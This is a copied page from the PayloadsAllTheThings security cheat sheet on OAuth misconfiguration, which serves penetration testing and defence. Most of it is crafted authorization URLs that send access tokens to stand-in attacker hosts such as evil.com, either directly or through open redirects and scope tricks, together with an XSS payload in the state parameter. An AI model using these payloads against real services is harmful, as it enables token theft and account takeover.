fetched 2026-12-10 by the taxonomy lane from https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/OAuth%20Misconfiguration/README.md (raw file read through the GitHub contents API). Public source, no request sent to a target host. Requested register key: X124.

[1] PayloadsAllTheThings, OAuth Misconfiguration — github.com (repository last updated 2026; no per-page date shown)
https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/OAuth%20Misconfiguration/README.md

# OAuth Misconfiguration

## Grabbing OAuth Token via redirect_uri

Redirect to a controlled domain to get the access token

```
https://www.example.com/signin/authorize?[...]&redirect_uri=https://demo.example.com/loginsuccessful
https://www.example.com/signin/authorize?[...]&redirect_uri=https://localhost.evil.com
```

Redirect to an open redirect on the provider's domain

```
https://www.example.com/oauth20_authorize.srf?[...]&redirect_uri=https://accounts.google.com/BackToAuthSubTarget?next=https://evil.com
https://www.example.com/oauth2/authorize?[...]&redirect_uri=https%3A%2F%2Fapps.facebook.com%2Fattacker%2F
```

OAuth implementations should never whitelist entire domains, only a few URLs so that "redirect_uri" can't be pointed to an Open Redirect.

Sometimes you need to change the scope to an invalid one to bypass a filter on redirect_uri:

```
https://www.example.com/admin/oauth/authorize?[...]&scope=a&redirect_uri=https://evil.com
```

## Executing XSS via redirect_uri

```
https://example.com/oauth/v1/authorize?[...]&redirect_uri=data%3Atext%2Fhtml%2Ca&state=<script>alert('XSS')</script>
```

## State parameter

> The client MUST implement CSRF protection for its redirection URI. This is typically accomplished by requiring any request sent to the redirection URI endpoint to include a value that binds the request to the user-agent's authenticated state. The client SHOULD utilize the "state" request parameter to deliver this value to the authorization server when making an authorization request.
